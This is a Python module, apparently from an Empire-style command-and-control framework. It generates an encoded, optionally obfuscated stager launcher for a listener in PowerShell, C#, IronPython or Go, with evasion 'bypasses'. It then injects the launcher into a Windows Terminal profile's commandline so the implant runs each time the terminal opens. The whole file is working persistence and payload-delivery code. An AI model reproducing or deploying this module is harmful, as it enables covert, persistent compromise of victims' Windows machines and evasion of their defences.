from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        listener_name = params.get("Listener", "")
        language = params.get("Language", "powershell")
        obf = params.get("Obfuscate", False)
        obf_cmd = params.get("ObfuscateCommand", "")
        bypasses = params.get("Bypasses", "")
        user_agent = params.get("UserAgent", "default")
        proxy = params.get("Proxy", "default")
        proxy_creds = params.get("ProxyCreds", "default")
        profile_name = params.get("ProfileName", "")

        if not listener_name:
            raise ModuleValidationException("Listener is required.")

        if not context.main_menu.listenersv2.get_active_listener_by_name(listener_name):
            raise ModuleValidationException(f"[!] Invalid listener: {listener_name}")

        lang = language.lower()
        if lang == "powershell":
            launcher = context.main_menu.stagergenv2.generate_launcher(
                listener_name=listener_name,
                language="powershell",
                encode=True,
                obfuscate=obf,
                obfuscation_command=obf_cmd,
                user_agent=user_agent,
                proxy=proxy,
                proxy_creds=proxy_creds,
                bypasses=bypasses,
            )
        elif lang in ("csharp", "ironpython"):
            launcher = context.main_menu.stagergenv2.generate_exe_oneliner(
                language=lang,
                obfuscate=obf,
                obfuscation_command=obf_cmd,
                encode=True,
                listener_name=listener_name,
            )
        elif lang == "go":
            launcher = context.main_menu.stagergenv2.generate_go_exe_oneliner(
                language=lang,
                obfuscate=obf,
                obfuscation_command=obf_cmd,
                encode=True,
                listener_name=listener_name,
            )
        else:
            raise ModuleValidationException(f"Language '{language}' not supported.")

        if not launcher or not launcher.strip():
            raise ModuleValidationException("[!] Error in launcher command generation.")

        # Escape single quotes for the PS single-quoted string in script_end.
        # The launcher is passed to Set-WindowsTerminalProfile -Command, which
        # injects it into the settings.json commandline field at runtime.
        escaped_launcher = launcher.replace("'", "''")
        escaped_profile = profile_name.replace("'", "''")

        script_end = f"Set-WindowsTerminalProfile -Command '{escaped_launcher}'"
        if profile_name:
            script_end += f" -ProfileName '{escaped_profile}'"

        return context.finish(script_end)
